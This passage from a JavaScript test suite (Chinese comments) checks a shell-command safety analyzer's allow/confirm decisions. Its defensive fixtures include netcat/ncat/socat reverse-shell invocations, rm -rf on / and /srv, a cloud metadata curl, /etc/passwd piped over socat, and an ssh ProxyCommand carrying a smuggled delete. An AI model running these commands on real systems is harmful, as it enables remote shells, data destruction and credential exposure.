  // 路径精确；证据层将文件计为一条并遍历目录。
  const sevenRecursive = command('7z', ['a', '-r', '-sdel', 'out.7z', 'src/'])
  assert.deepEqual(sevenRecursive.operations[0].target, { kind: 'exact', paths: ['src/'] })
  assert.equal(sevenRecursive.operations[0].recursive, true)
})

test('无移动/删除开关的归档工具保持无事实', () => {
  for (const [name, args] of [['7z', ['a', 'out.7z', 'data.txt']], ['zip', ['-r', 'out.zip', 'src']]]) {
    const result = command(name, args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
})

test('成员不可证明的归档成员删除保持非空已知范围', () => {
  const dynamic = command('zip', ['-m', 'out.zip', null])
  assert.equal(dynamic.operations[0].target.kind, 'unknown')
  assert.ok(dynamic.operations[0].target.knownScope.length > 0)
  const wildcard = command('7z', ['a', '-sdel', 'out.7z', '*.log'])
  assert.equal(wildcard.operations[0].target.kind, 'unknown')
  assert.ok(wildcard.operations[0].target.knownScope.length > 0)
})

// --- DSR-031 决定 3：sgdisk / parted 分区表写入 -----------------------

test('sgdisk 写入子命令消耗其值并面向设备', () => {
  for (const args of [
    ['-d', '1', '/dev/sda'],
    ['-n', '1:2048:4096', '/dev/sda'],
    ['-t', '1:8300', '/dev/sda'],
    ['-t1:8300', '/dev/sda'],
    ['-A', '1:set:2', '/dev/sda'],
    ['-c', '1:name', '/dev/sda'],
    ['--typecode=1:8300', '/dev/sda'],
    ['-o', '/dev/sda'],
    ['--clear', '/dev/sda'],
  ]) {
    const result = command('sgdisk', args)
    assert.equal(result.operations[0]?.action, 'write-content', JSON.stringify(args))
    assert.deepEqual(result.operations[0]?.target, { kind: 'exact', paths: ['/dev/sda'] }, JSON.stringify(args))
    assert.deepEqual(result.operations[0]?.details, { deviceMutation: true }, JSON.stringify(args))
  }
})

test('sgdisk -P 是试运行，-p 保持只读', () => {
  const pretend = command('sgdisk', ['-P', '-Z', '/dev/sda'])
  assert.deepEqual(pretend.operations, [])
  assert.deepEqual(pretend.candidates, [])
  const print = command('sgdisk', ['-p', '/dev/sda'])
  assert.deepEqual(print.operations, [])
  assert.deepEqual(print.candidates, [])
})

test('parted resizepart 是分区表写入', () => {
  const result = command('parted', ['/dev/sda', 'resizepart', '1', '100%'])
  assert.equal(result.operations[0].action, 'write-content')
  assert.deepEqual(result.operations[0].target, { kind: 'exact', paths: ['/dev/sda'] })
  assert.deepEqual(result.operations[0].details, { deviceMutation: true })
})

test('发往远程目的地的 rsync --delete 按远程范围确认', async () => {
  const remote = command('rsync', ['--delete', './src/', 'user@host:/dst/'])
  const operation = remote.operations.find((entry) => entry.action === 'delete')
  assert.ok(operation)
  assert.deepEqual(operation.target, {
    kind: 'unknown',
    reason: 'rsync-remote-delete-target',
    knownScope: ['rsync --delete ./src/ -> user@host:/dst/'],
  })
  const decision = await decideOperations(remote.operations)
  assert.equal(decision.kind, 'confirm')
  assert.equal(decision.ruleId, 'data.delete.dynamic')
  const local = command('rsync', ['--delete', './src/', '/abs/dst/'])
  assert.deepEqual(local.operations.find((entry) => entry.action === 'delete').target, { kind: 'subtree', root: '/abs/dst/' })
})

// --- P0-1：PowerShell 单元仍分析外部程序 ------------------------

test('PowerShell 单元以自身语法分析外部程序', async () => {
  const ssh = await evaluatePipeline('ssh host rm -rf /srv/x', { language: 'powershell' })
  assert.equal(ssh.decision.kind, 'confirm', 'ssh 远程删除不得放行')
  assert.equal(ssh.decision.ruleId, 'data.delete.dynamic')
  assert.ok(ssh.analysis.operations.some((entry) => entry.action === 'delete'))

  const metadata = await evaluatePipeline('curl http://169.254.169.254/latest/meta-data/', { language: 'powershell' })
  assert.equal(metadata.decision.kind, 'confirm')
  assert.equal(metadata.decision.ruleId, 'execution.unverified-effect')

  const docker = await evaluatePipeline("docker run --rm -v /srv:/mnt alpine sh -c 'rm -rf /mnt/x'", { language: 'powershell' })
  assert.equal(docker.decision.kind, 'confirm')
  assert.equal(docker.decision.ruleId, 'data.delete.dynamic')
  assert.ok(docker.analysis.operations.some((entry) => entry.action === 'delete'))

  const tar = await evaluatePipeline('tar --remove-files -cf o.tar a.txt', { language: 'powershell' })
  assert.ok(tar.analysis.operations.some((entry) => entry.action === 'delete'), 'tar --remove-files 必须产生删除事实')
})

test('PowerShell 常规用法保持放行，零候选', async () => {
  for (const text of [
    'Get-Process',
    'Get-ChildItem | Select-Object Name',
    'curl -s https://example.com',
    'ssh host ls',
    'docker ps',
    'tar -tzf o.tgz',
  ]) {
    const { analysis, decision } = await evaluatePipeline(text, { language: 'powershell' })
    assert.deepEqual(analysis.candidates, [], text)
    assert.deepEqual(analysis.operations.filter((entry) => entry.action === 'delete'), [], text)
    assert.equal(decision.kind, 'allow', text)
  }
})

// --- P0-3：归档工具默认递归进入目录成员 -----------------

test('tar 与 7z 目录成员即便无尾斜杠也是递归的', () => {
  for (const [name, args] of [
    ['tar', ['--remove-files', '-cf', 'o.tar', 'src']],
    ['7z', ['a', '-sdel', 'o.7z', 'src']],
  ]) {
    const result = command(name, args)
    assert.deepEqual(result.operations[0]?.target, { kind: 'exact', paths: ['src'] }, JSON.stringify(args))
    assert.equal(result.operations[0]?.recursive, true, JSON.stringify(args))
  }
  const dirLike = command('tar', ['--remove-files', '-cf', 'o.tar', 'src/'])
  assert.deepEqual(dirLike.operations[0].target, { kind: 'subtree', root: 'src/' })
  assert.equal(dirLike.operations[0].recursive, true)
  const zip = command('zip', ['-m', 'o.zip', 'src'])
  assert.notEqual(zip.operations[0].recursive, true, 'zip 仅在 -r 或尾部分隔符时递归')
})

test('目录归档成员被计入删除清点', async (t) => {
  const dir = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'gr-archive-')))
  t.after(() => fs.rm(dir, { recursive: true, force: true }))
  await Promise.all(Array.from({ length: 25 }, (_, index) => fs.writeFile(path.join(dir, `f${index}.txt`), 'x')))
  const result = command('tar', ['--remove-files', '-cf', path.join(dir, 'o.tar'), dir], {
    context: { domain: 'host', platform: process.platform, cwd: process.cwd() },
  })
  const operation = result.operations.find((entry) => entry.action === 'delete')
  assert.ok(operation)
  assert.equal(operation.recursive, true)
  assert.deepEqual(operation.target, { kind: 'exact', paths: [dir] })
  const decision = await decideOperations(result.operations)
  assert.equal(decision.kind, 'confirm', '25 文件目录不得作为单条放行条目通过')
  assert.equal(decision.ruleId, 'data.delete.bulk')
})

// --- P0-4：docker 选项扫描保留主机暴露触发 ---------------

test('用 = 附着的 docker 选项值或未知选项保持 bind 检测', async () => {
  for (const text of [
    "docker run --rm --ipc=host -v /srv:/mnt alpine sh -c 'rm -rf /mnt/x'",
    "docker run --rm -v=/srv:/mnt alpine sh -c 'rm -rf /mnt/x'",
  ]) {
    const { analysis, decision } = await evaluatePipeline(text)
    const operation = analysis.operations.find((entry) => entry.action === 'delete')
    assert.ok(operation, text)
    assert.equal(operation.context.domain, 'container', text)
    assert.equal(decision.kind, 'confirm', text)
    assert.equal(decision.ruleId, 'data.delete.dynamic', text)
  }
  // 未知裸选项使载荷边界未证：当主机暴露
  // 已被检测到，调用必须经候选确认，绝不放行。
  const boundary = await evaluatePipeline("docker run --rm --frobnicate -v /srv:/mnt alpine echo hi")
  assert.equal(boundary.analysis.candidates.length, 1)
  assert.equal(boundary.analysis.candidates[0].kind, 'unverified-effect')
  assert.equal(boundary.decision.kind, 'confirm')
  assert.equal(boundary.decision.ruleId, 'execution.unverified-effect')
})

test('无主机暴露的 docker 在选项扫描后保持放行', async () => {
  for (const text of [
    'docker run --rm --ipc host alpine echo hi',
    "docker run --rm -v data-vol:/data alpine sh -c 'rm -rf /data/x'",
    'docker ps',
  ]) {
    const { analysis, decision } = await evaluatePipeline(text)
    assert.deepEqual(analysis.operations, [], text)
    assert.deepEqual(analysis.candidates, [], text)
    assert.equal(decision.kind, 'allow', text)
  }
})

// --- DSR-032 决定 1：git restore --staged 只重写索引 -----------------

test('git restore --staged 不产生工作树事实', async () => {
  for (const args of [['restore', '--staged', 'a.txt', 'b.txt'], ['restore', '-S', 'a.txt'], ['restore', '--staged', '.'],
    ['restore', '--staged', '--', '-dashname']]) {
    const result = command('git', args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
    const decision = await decideOperations(result.operations)
    assert.equal(decision.kind, 'allow', JSON.stringify(args))
  }
  // 无 `--staged` 或显式工作树选择器，保持工作树 restore。
  for (const args of [['restore', 'a.txt'], ['restore', '-W', 'a.txt'], ['restore', '--worktree', 'a.txt'],
    ['restore', '--staged', '--worktree', 'a.txt']]) {
    const operation = command('git', args).operations[0]
    assert.equal(operation?.action, 'git-restore', JSON.stringify(args))
    assert.deepEqual(operation?.target, { kind: 'unknown', reason: 'git-evidence' }, JSON.stringify(args))
  }
  // I3：`--` 之后，前导连字符 token 是 pathspec，绝非选项。
  const dash = command('git', ['restore', '--', '-dashname']).operations[0]
  assert.equal(dash?.action, 'git-restore')
  assert.deepEqual(dash?.details.args, ['--', '-dashname'])
})

// --- 覆盖：mv / Move-Item move-source 事实与判定映射 ----------------

test('mv 与 Move-Item 报告递归 move-source 目标', () => {
  const mv = command('mv', ['-r', 'src/', 'dst/']).operations.find((op) => op.action === 'move-source')
  assert.deepEqual(mv.target, { kind: 'subtree', root: 'src/' })
  assert.equal(mv.recursive, true)
  // 单文件移动仍建模为递归源（mv 可能重命名树）。
  const single = command('mv', ['src/a.txt', 'dst/']).operations.find((op) => op.action === 'move-source')
  assert.deepEqual(single.target, { kind: 'subtree', root: 'src/a.txt' })
  assert.equal(single.recursive, true)
  const ps = command('Move-Item', ['-Recurse', 'src', 'dst'], {
    powershell: true, context: { domain: 'host', platform: 'win32', cwd: 'C:\\fixture' },
  }).operations.find((op) => op.action === 'move-source')
  assert.deepEqual(ps.target, { kind: 'subtree', root: 'src' })
  assert.equal(ps.recursive, true)
})

const emptyInventory = { kind: 'exact', count: 0, files: [], links: [], directories: [], roots: [], unknown: [] }
function decideOperationsWith(operations, inventory) {
  return decide({
    analysisStatus: 'complete', operations, candidates: [], gaps: [], identities: [],
    inventory, protectedHits: [], exemptions: [], issues: [],
  }, {})
}

test('move-source 映射到 data.move.source；移动/删除混合使用删除回退', () => {
  const moveOps = command('mv', ['src/a.txt', 'dst/']).operations.filter((op) => op.action === 'move-source')
  const pure = decideOperationsWith(moveOps, emptyInventory)
  assert.equal(pure.kind, 'allow')
  assert.equal(pure.ruleId, 'data.move.source')
  const deleteOps = command('rm', ['b.txt']).operations
  const mixed = decideOperationsWith([...moveOps, ...deleteOps], { ...emptyInventory, count: 2 })
  assert.equal(mixed.ruleId, 'data.delete.ordinary')
  const bulk = decideOperationsWith([...moveOps, ...deleteOps], { ...emptyInventory, count: 25 })
  assert.equal(bulk.ruleId, 'data.delete.bulk')
  // 动态删除加移动回退到通用动态删除规则。
  const pattern = command('find', ['.', '-name', '*.log', '-delete']).operations
  const dynamic = decideOperationsWith([...moveOps, ...pattern], emptyInventory)
  assert.equal(dynamic.ruleId, 'data.delete.dynamic')
})

// --- DSR-032 决定 3：nc / ncat / socat 执行通道与本地读取 ----------

test('nc、ncat 与 socat 执行通道成为动态执行候选', async () => {
  for (const [name, args] of [
    ['nc', ['-e', '/bin/sh', '10.0.0.1', '4444']],
    ['nc', ['--exec', '/bin/sh', 'host', '1']],
    ['nc', ['-c', '/bin/sh', 'host', '1']],
    ['ncat', ['--exec=/bin/sh', 'host', '1']],
    ['ncat', ['-e', '/bin/sh', 'host', '1']],
    ['ncat', ['-c', '/bin/sh', 'host', '1']],
    ['socat', ['TCP-LISTEN:1,fork', 'EXEC:/bin/sh']],
    ['socat', ['TCP-LISTEN:1,fork', 'SYSTEM:rm -rf /']],
  ]) {
    const result = command(name, args)
    assert.deepEqual(result.operations, [], JSON.stringify([name, ...args]))
    assert.equal(result.candidates[0]?.kind, 'dynamic-execution', JSON.stringify([name, ...args]))
    assert.ok(result.candidates[0]?.knownScope?.length > 0, JSON.stringify([name, ...args]))
    const decision = await decideOperations(result.operations, result.candidates)
    assert.equal(decision.ruleId, 'execution.dynamic-command', JSON.stringify([name, ...args]))
  }
})

test('socat FILE/OPEN 地址读取本地路径，CREATE 写入一个', () => {
  const file = command('socat', ['FILE:/etc/passwd', 'TCP:host:1']).operations[0]
  assert.equal(file?.action, 'read-content')
  assert.deepEqual(file?.target, { kind: 'exact', paths: ['/etc/passwd'] })
  const open = command('socat', ['OPEN:/tmp/x,rdonly', 'TCP:host:1']).operations[0]
  assert.deepEqual(open?.target, { kind: 'exact', paths: ['/tmp/x'] })
  const create = command('socat', ['CREATE:/tmp/out', 'TCP:host:1']).operations[0]
  assert.equal(create?.action, 'write-content')
  assert.deepEqual(create?.target, { kind: 'exact', paths: ['/tmp/out'] })
})

test('普通监听与连接保持放行，零候选', () => {
  for (const [name, args] of [
    ['nc', ['-l', '8080']],
    ['nc', ['-l', '-p', '8080']],
    ['nc', ['host', '8080']],
    ['ncat', ['-l', '8080']],
    ['telnet', ['host']],
    ['socat', ['-h']],
    ['socat', ['-V']],
  ]) {
    const result = command(name, args)
    assert.deepEqual(result.operations, [], JSON.stringify([name, ...args]))
    assert.deepEqual(result.candidates, [], JSON.stringify([name, ...args]))
  }
})

// --- DSR-032 决定 4（第二波）：反向转发 / SOCKS 属于隧道事实 ---

test('ssh 反向转发与 SOCKS 作为未验证效果确认', async () => {
  for (const args of [
    ['-R', '8080:localhost:3082', 'host'],
    ['-R8080:localhost:3082', 'host'],
    ['-D', '1080', 'host'],
    ['-D1080', 'host'],
  ]) {
    const result = command('ssh', args)
    assert.equal(result.candidates[0]?.kind, 'unverified-effect', JSON.stringify(args))
    assert.ok(result.candidates[0]?.knownScope?.length > 0, JSON.stringify(args))
    const decision = await decideOperations(result.operations, result.candidates)
    assert.equal(decision.kind, 'confirm', JSON.stringify(args))
    assert.equal(decision.ruleId, 'execution.unverified-effect', JSON.stringify(args))
  }
})

test('ssh 本地转发、跳板主机、ProxyJump 与普通远程命令保持放行', () => {
  for (const args of [['-L', '8080:localhost:80', 'host'], ['host', 'ls'], ['-o', 'BatchMode=yes', 'host', 'ls'],
    ['-J', 'bastion', 'host'], ['-Jbastion', 'host'], ['-o', 'ProxyJump=bastion', 'host']]) {
    const result = command('ssh', args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
})

test('ssh 隧道与其远程命令事实共存', async () => {
  const result = command('ssh', ['-R', '8080:localhost:3082', 'host', 'rm', '-rf', '/srv'])
  assert.equal(result.candidates[0]?.kind, 'unverified-effect')
  assert.equal(result.children[0]?.source.text, 'rm -rf /srv')
  assert.equal(result.children[0]?.context.domain, 'ssh')
})

// --- DSR-032 决定 6：zip -d / --delete 移除归档条目 --------------------

test('zip -d/--delete 确认归档条目范围', async () => {
  for (const args of [['-d', 'out.zip', 'dir/*'], ['--delete', 'out.zip', 'a.txt']]) {
    const result = command('zip', args)
    const operation = result.operations[0]
    assert.equal(operation?.action, 'delete', JSON.stringify(args))
    assert.equal(operation?.target.kind, 'unknown', JSON.stringify(args))
    assert.equal(operation?.target.reason, 'zip-entry-delete', JSON.stringify(args))
    assert.ok(operation?.target.knownScope.includes('out.zip'), JSON.stringify(args))
    const decision = await decideOperations(result.operations)
    assert.equal(decision.kind, 'confirm', JSON.stringify(args))
    assert.equal(decision.ruleId, 'data.delete.dynamic', JSON.stringify(args))
  }
  for (const args of [['-d', 'out.zip'], ['-d'], ['-r', 'out.zip', 'src/']]) {
    const result = command('zip', args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
})

// --- DSR-032 决定 7：parted 交互会话 ---------------------------------

test('带设备而无子命令的 parted 是设备写入入口', async () => {
  // 任何运行器上都不可能存在的设备命名空间路径。`/dev/` 保持设备
  // 命名空间，因此条目分类不变，同时身份探测的 ENOENT
  // 分支使「设备身份未证」确定。真实的 `/dev/sda` 曾使
  // 判定依赖运行器硬件：可证明的物理磁盘返回
  // catastrophic.device，不可证明者返回 check-failed 拒绝，而非预期的
  // 确认。已证明身份的拒绝路径仍由「a proven device identity
  // denies the erase (catastrophic.device)」与 target-evidence 设备探测覆盖。
  const device = '/dev/dsh-fixture-no-such-device'
  const result = command('parted', [device])
  const write = result.operations.find((entry) => entry.action === 'write-content')
  assert.ok(write)
  assert.deepEqual(write.target, { kind: 'exact', paths: [device] })
  assert.deepEqual(write.details, { deviceMutation: true })
  assert.equal(result.candidates[0]?.kind, 'unverified-effect')
  assert.ok(result.candidates[0]?.knownScope?.length > 0)
  const decision = await decideOperations(result.operations, result.candidates)
  assert.equal(decision.kind, 'confirm')
  assert.equal(decision.ruleId, 'execution.unverified-effect')
  // 经 stdin 供给的脚本保持相同 argv 形状（`printf … | parted <device>`）。
  const piped = command('parted', [device], { pipeline: { index: 1, source: "printf 'rm 1\\n'" } })
  assert.ok(piped.operations.some((entry) => entry.action === 'write-content'))
  assert.equal(piped.candidates[0]?.kind, 'unverified-effect')
})

test('parted 只读与无操作数形态保持放行', () => {
  for (const args of [['-l'], ['-m'], ['-v'], ['--version'], ['/dev/sda', 'print'], []]) {
    const result = command('parted', args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
})

// --- DSR-032 决定 8：带删除族的 cmd 控制流 ----------------------

test('cmd 控制流加删除族按字面范围确认', async () => {
  const result = command('cmd', ['/c', 'if exist x del /s /q x'])
  const operation = result.operations[0]
  assert.equal(operation?.action, 'delete')
  assert.deepEqual(operation?.target.kind, 'unknown')
  assert.equal(operation?.target.reason, 'cmd-control-flow')
  assert.ok(operation?.target.knownScope[0].includes('if exist'))
  const decision = await decideOperations(result.operations)
  assert.equal(decision.kind, 'confirm')
  assert.equal(decision.ruleId, 'data.delete.dynamic')
  // `%VAR%` 展开加删除词是相同的确认范围。
  const variable = command('cmd', ['/c', 'del /q "%TEMP%\\*.log"'])
  assert.equal(variable.operations[0]?.target.reason, 'cmd-control-flow')
  // 无删除词的控制流保持 cmd-inline 缺口（放行）。
  const forLoop = command('cmd', ['/c', 'for %f in (*.txt) do echo %f'])
  assert.deepEqual(forLoop.operations, [])
  assert.deepEqual(forLoop.candidates, [])
  assert.ok(forLoop.gaps.includes('cmd-inline'))
  // 既有 `/s` 删除分支不变（无控制流标记）。
  const subDirs = command('cmd', ['/c', 'rmdir /s /q build'])
  assert.equal(subDirs.operations[0]?.target.kind, 'subtree')
  // ssh `cmd /c` 通道在其自身域中获得相同范围事实（D2）。
  const sshCmd = command('ssh', ['host', 'cmd.exe', '/c', 'if exist x del /s /q x'])
  assert.equal(sshCmd.operations[0]?.target.reason, 'cmd-control-flow')
  assert.equal(sshCmd.operations[0]?.context.domain, 'ssh')
})

// --- DSR-032 第二波：覆盖缺口闭合及其带来的误报 --

test('netcat 与 nc.traditional 到达相同执行通道分析', async () => {
  for (const [name, args, scope] of [
    ['netcat', ['-e', '/bin/sh', 'h', '4444'], 'netcat -e /bin/sh'],
    ['nc.traditional', ['-c', '/bin/sh', 'h', '4444'], 'nc.traditional -c /bin/sh'],
    ['ncat', ['--sh-exec', '/bin/sh', 'h', '4444'], 'ncat --sh-exec /bin/sh'],
    ['ncat', ['--sh-exec=/bin/sh', 'h', '4444'], 'ncat --sh-exec /bin/sh'],
    ['ncat', ['--lua-exec=/bin/sh', 'h', '4444'], 'ncat --lua-exec /bin/sh'],
    ['nc', ['--exec', '/bin/sh', 'h', '4444'], 'nc --exec /bin/sh'],
  ]) {
    const result = command(name, args)
    assert.deepEqual(result.operations, [], JSON.stringify([name, ...args]))
    assert.equal(result.candidates[0]?.kind, 'dynamic-execution', JSON.stringify([name, ...args]))
    assert.deepEqual(result.candidates[0]?.knownScope, [scope], JSON.stringify([name, ...args]))
    const decision = await decideOperations(result.operations, result.candidates)
    assert.equal(decision.kind, 'confirm', JSON.stringify([name, ...args]))
    assert.equal(decision.ruleId, 'execution.dynamic-command', JSON.stringify([name, ...args]))
  }
  // 包名拼写保持普通监听/连接放行。
  for (const [name, args] of [['netcat', ['-l', '8080']], ['nc.traditional', ['host', '443']]]) {
    const result = command(name, args)
    assert.deepEqual(result.operations, [], JSON.stringify([name, ...args]))
    assert.deepEqual(result.candidates, [], JSON.stringify([name, ...args]))
  }
})

test('socat 仅在有网络地址时报告执行与文件事实', async () => {
  const exec = command('socat', ['TCP:drop.example:443', 'EXEC:/bin/sh'])
  assert.deepEqual(exec.operations, [])
  assert.deepEqual(exec.candidates.map((entry) => entry.kind), ['dynamic-execution'])
  const decision = await decideOperations(exec.operations, exec.candidates)
  assert.equal(decision.ruleId, 'execution.dynamic-command')
  // 当对端为远程时，socat 本地文件地址保持读写事实。
  const file = command('socat', ['TCP:host:1', 'FILE:/etc/passwd']).operations[0]
  assert.equal(file?.action, 'read-content')
  assert.deepEqual(file?.target, { kind: 'exact', paths: ['/etc/passwd'] })
  const create = command('socat', ['UDP:host:1', 'CREATE:/tmp/out']).operations[0]
  assert.equal(create?.action, 'write-content')
  // 两个本地端点不将任何内容移出主机：无候选、无文件事实。
  for (const args of [
    ['EXEC:cat', 'UNIX-CONNECT:/tmp/x'],
    ['EXEC:/bin/sh', 'UNIX-CONNECT:/tmp/x'],
    ['STDIO', 'UNIX-CONNECT:/tmp/local.sock'],
    ['FILE:/etc/passwd', 'UNIX-CONNECT:/tmp/x'],
    ['SYSTEM:rm -rf /', 'OPEN:/tmp/x'],
  ]) {
    const result = command('socat', args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
  // 监听的网络地址是网络地址。
  assert.equal(command('socat', ['TCP-LISTEN:1,fork', 'EXEC:/bin/sh']).candidates[0]?.kind, 'dynamic-execution')
  assert.equal(command('socat', ['UDP4-LISTEN:1', 'SYSTEM:rm -rf /']).candidates[0]?.kind, 'dynamic-execution')
})

test('ssh ProxyCommand 将其值作为本地命令文本运行', async () => {
  // 该值是本地命令行，因此其删除是主机域事实。
  const { analysis, decision } = await evaluatePipeline(`ssh -o ProxyCommand='bash -c "rm -rf /srv/*"' host`)
  const operation = analysis.operations.find((entry) => entry.action === 'delete')
  assert.ok(operation, `期望删除操作，实际得到 ${JSON.stringify(analysis.operations)}`)
  assert.deepEqual(operation.target, { kind: 'pattern', base: '/srv/', pattern: '*', dialect: 'posix' })
  assert.equal(operation.context.domain, 'host')
  assert.deepEqual(analysis.candidates, [])
  assert.equal(decision.kind, 'confirm')
  assert.equal(decision.ruleId, 'data.delete.dynamic')
  // 普通连接代理命令不证明任何内容，保持放行。
  const plain = await evaluatePipeline("ssh -o ProxyCommand='nc %h %p' host")
  assert.deepEqual(plain.analysis.operations, [])
  assert.deepEqual(plain.analysis.candidates, [])
  assert.equal(plain.decision.kind, 'allow')
  // 分离与附着的 `-o` 拼写到达同一子单元；两者都
  // 不添加旧的隧道候选。
  const separate = command('ssh', ['-o', 'ProxyCommand=bash -c "rm -rf /srv/*"', 'host'])
  assert.deepEqual(separate.children[0]?.source, { kind: 'inline', text: 'bash -c "rm -rf /srv/*"' })
  assert.deepEqual(separate.candidates, [])
  const attached = command('ssh', ['-oProxyCommand=nc', 'host'])
  assert.deepEqual(attached.children[0]?.source, { kind: 'inline', text: 'nc' })
  assert.equal(attached.children[0]?.language, 'posix')
  assert.deepEqual(attached.candidates, [])
})

test('tar --delete 与 7z d 确认归档条目范围', async () => {
  for (const [name, args, scope] of [
    ['tar', ['--delete', '-f', 'a.tar', 'member'], ['a.tar', 'member']],
    ['tar', ['--delete', '--file=a.tar', 'dir/*'], ['a.tar', 'dir/*']],
    ['7z', ['d', 'a.7z', 'member'], ['a.7z', 'member']],
    ['7z', ['d', 'a.7z', 'x.txt', 'y.txt'], ['a.7z', 'x.txt', 'y.txt']],
  ]) {
    const result = command(name, args)
    const operation = result.operations[0]
    assert.equal(operation?.action, 'delete', JSON.stringify([name, ...args]))
    assert.deepEqual(operation?.target,
      { kind: 'unknown', reason: 'archive-entry-delete', knownScope: scope }, JSON.stringify([name, ...args]))
    assert.deepEqual(result.candidates, [], JSON.stringify([name, ...args]))
    const decision = await decideOperations(result.operations)
    assert.equal(decision.kind, 'confirm', JSON.stringify([name, ...args]))
    assert.equal(decision.ruleId, 'data.delete.dynamic', JSON.stringify([name, ...args]))
  }
  // 缺失归档或成员清单是用法错误：缺口，不编造事实。
  for (const [name, args] of [['tar', ['--delete', '-f', 'a.tar']], ['tar', ['--delete', 'a.tar', 'member']],
    ['7z', ['d', 'a.7z']], ['7z', ['d']]]) {
    const result = command(name, args)
    assert.deepEqual(result.operations, [], JSON.stringify([name, ...args]))
    assert.deepEqual(result.candidates, [], JSON.stringify([name, ...args]))
  }
  // 其他 tar/7z 形态不变。
  assert.deepEqual(command('tar', ['-xzf', 'a.tgz']).operations, [])
  assert.deepEqual(command('tar', ['--remove-files', '-cf', 'o.tar', 'src/']).operations[0].target,
    { kind: 'subtree', root: 'src/' })
  assert.deepEqual(command('7z', ['a', 'out.7z', 'src/']).operations, [])
  assert.deepEqual(command('7z', ['a', '-sdel', 'out.7z', 'src/']).operations[0].target,
    { kind: 'exact', paths: ['src/'] })
})

test('parted 读取缩写与只读 stdin 脚本保持放行', async () => {
  for (const args of [['/dev/sda', 'p'], ['/dev/sda', 'h'], ['/dev/sda', 'q'], ['/dev/sda', 'u'],
    ['/dev/sda', 'print'], ['-l']]) {
    const result = command('parted', args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
  // 管道来源指明 stdin 脚本：`p` 打印且不能写入。
  const read = command('parted', ['/dev/sda'], { pipeline: { index: 1, source: 'printf p\\n' } })
  assert.deepEqual(read.operations, [])
  assert.deepEqual(read.candidates, [])
  // 写入脚本保持交互会话候选（绝不静默放行）。
  const write = command('parted', ['/dev/sda'], { pipeline: { index: 1, source: "printf 'rm 1\\n'" } })
  assert.equal(write.candidates[0]?.kind, 'unverified-effect')
  assert.ok(write.candidates[0]?.knownScope?.length > 0)
  // 真实 PowerShell 管道：由脚本词决定，而非设备操作数。
  const real = await evaluatePipeline("printf 'p\\n' | parted /dev/sda", { language: 'powershell' })
  assert.deepEqual(real.analysis.candidates, [])
  assert.equal(real.decision.kind, 'allow')
})

test('cmd 删除族仅在命令位置被读取', async () => {
  // `echo`/`rem` 参数文本是数据，即便紧邻控制流标记。
  for (const body of ['for %f in (*.tmp) do echo del %f', 'if exist x echo del /s /q y',
    'rem rd /s /q C:\\x', 'for %f in (*.txt) do type %f']) {
    const result = command('cmd', ['/c', body])
    assert.deepEqual(result.operations, [], body)
    assert.deepEqual(result.candidates, [], body)
  }
  // 命令位置：`do` 之后、`( … )` 之内、`else` 之后、`start`/`call` 之后，
  // 以及 `if` 条件之后。
  for (const body of ['for /d %A in (*) do rd /q %A', 'if exist x (del /s /q x) else (del /s /q y)',
    'echo %PATH% & rd /s /q C:\\build', 'start "" del /q C:\\x', 'call del /q C:\\x', '(del /s /q C:\\x)']) {
    const result = command('cmd', ['/c', body])
    assert.equal(result.operations[0]?.target.reason, 'cmd-control-flow', body)
  }
  // 真实分析器确认 for 循环体并保持 echo 正文放行。
  const confirmed = await evaluatePipeline('cmd /c "for /d %A in (*) do rd /q %A"', { language: 'powershell' })
  assert.equal(confirmed.decision.kind, 'confirm')
  assert.equal(confirmed.decision.ruleId, 'data.delete.dynamic')
  assert.deepEqual(confirmed.analysis.candidates, [])
  const data = await evaluatePipeline('cmd /c "for %f in (*.tmp) do echo del %f"', { language: 'powershell' })
  assert.deepEqual(data.analysis.operations, [])
  assert.deepEqual(data.analysis.candidates, [])
  assert.equal(data.decision.kind, 'allow')
})

test('cmd /k 通过相同控制流分析运行其正文', async () => {
  const del = command('cmd', ['/k', 'del /s /q C:\\build'])
  assert.equal(del.operations[0]?.target.reason, 'cmd-del-recursive-match')
  const delDecision = await decideOperations(del.operations)
  assert.equal(delDecision.kind, 'confirm')
  assert.equal(delDecision.ruleId, 'data.delete.dynamic')
  const flow = command('cmd', ['/k', 'if exist x del /s /q x'])
  assert.equal(flow.operations[0]?.target.reason, 'cmd-control-flow')
  // 裸 `/k` 是交互提示：无正文、无事实。
  const bare = command('cmd', ['/k'])
  assert.deepEqual(bare.operations, [])
  assert.deepEqual(bare.candidates, [])
  assert.ok(bare.gaps.includes('cmd-inline'))
  // 真实分析器不再丢弃 `/k` 载荷。
  const { analysis, decision } = await evaluatePipeline('cmd /k "del /s /q C:\\build"', { language: 'powershell' })
  assert.ok(analysis.operations.some((entry) => entry.action === 'delete'))
  assert.equal(decision.kind, 'confirm')
  assert.equal(decision.ruleId, 'data.delete.dynamic')
})

test('DSR-032 细化：常规用法保持放行，零候选', async () => {
  for (const [text, language] of [
    ['nc -l 8080', 'bash'],
    ['nc host 443', 'bash'],
    ['socat EXEC:cat UNIX-CONNECT:/tmp/x', 'bash'],
    ['socat STDIO UNIX-CONNECT:/tmp/local.sock', 'bash'],
    ['ssh -J bastion host', 'bash'],
    ['ssh -L 8080:localhost:80 host', 'bash'],
    ["ssh -o ProxyCommand='nc %h %p' host", 'bash'],
    ['ssh -o ProxyJump=bastion host', 'bash'],
    ['parted /dev/sda p', 'bash'],
    ['parted -l', 'bash'],
    ['zip -r out.zip src/', 'bash'],
    ['tar -xzf a.tgz', 'bash'],
    ['7z a out.7z src/', 'bash'],
    ['cmd /c "echo %PATH%"', 'powershell'],
    ['cmd /c "for %f in (*.txt) do type %f"', 'powershell'],
    ['cmd /c dir', 'powershell'],
  ]) {
    const { analysis, decision } = await evaluatePipeline(text, { language })
    assert.deepEqual(analysis.candidates, [], text)
